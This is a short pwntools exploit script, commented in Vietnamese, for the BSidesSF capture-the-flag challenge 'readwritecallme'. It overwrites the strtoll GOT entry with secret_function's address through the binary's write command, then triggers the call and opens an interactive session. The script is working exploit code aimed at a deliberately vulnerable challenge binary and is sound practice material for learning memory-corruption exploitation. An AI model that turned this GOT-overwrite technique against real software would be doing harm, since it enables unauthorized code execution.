from pwn import *

# Thiết lập binary
elf = ELF('./readwritecallme')

# Chạy local để test
# p = process('./readwritecallme')
p = remote('readwritecallme-b32595e6.challenges.bsidessf.net', 4444) # Mở dòng này khi đánh giải

# 1. Tìm địa chỉ (No PIE nên địa chỉ là hằng số)
secret_func = elf.symbols['secret_function']
strtoll_got = elf.got['strtoll']

log.info(f"Targeting strtoll@GOT: {hex(strtoll_got)}")
log.info(f"Redirecting to secret_function: {hex(secret_func)}")

# 2. Thực hiện ghi đè (GOT Overwrite)
p.sendlineafter(b"GO", b"w")           # Lệnh write
p.sendline(hex(strtoll_got).encode())  # Ghi vào địa chỉ của strtoll@GOT
p.sendline(b"8")                      # Ghi 8 bytes (địa chỉ 64-bit)
p.send(p64(secret_func))               # Dữ liệu là địa chỉ hàm secret_function

# 3. Kích hoạt (Trigger)
# Sau khi ghi xong, vòng lặp main sẽ quay lại đầu và gọi:
# fgets(local_158, 0x20, stdin) -> ta gửi b"aaa"
# strtoll(local_178, ...)       -> Lúc này strtoll đã là secret_function!
p.sendline(b"r") # Gửi bất cứ thứ gì để vượt qua fgets đầu tiên
p.sendline(b"1337") # Khi main gọi strtoll để xử lý dòng này, nó sẽ nhảy vào secret_function

# 4. Nhận kết quả
p.interactive()